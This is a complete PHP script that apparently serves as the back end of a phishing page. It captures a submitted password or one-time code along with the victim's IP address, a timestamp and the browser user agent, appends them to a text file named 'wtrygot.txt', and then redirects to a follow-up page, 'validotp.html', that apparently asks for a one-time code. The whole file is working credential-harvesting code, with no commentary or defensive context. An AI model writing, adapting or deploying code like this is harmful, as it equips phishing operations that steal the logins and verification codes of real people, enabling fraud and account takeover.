<?php 
$fp = fopen("wtrygot.txt", "a"); 
$otp = $_POST['password'];
$ip=$_SERVER["REMOTE_ADDR"];
$date = date("m/d/y G.i:s", time());
$mnp = "\n";
$mnp .= "Mob: ".$otp."\n";
$mnp .= "IP:   ".$ip."\n";
$mnp .= "Date: ".$date."\n";
$mnp .= "UG: ".$_SERVER['HTTP_USER_AGENT']."\n";
$write = fwrite($fp, $mnp);
fclose($fp) ; 
header ("location: validotp.html"); 
exit; 
?>  
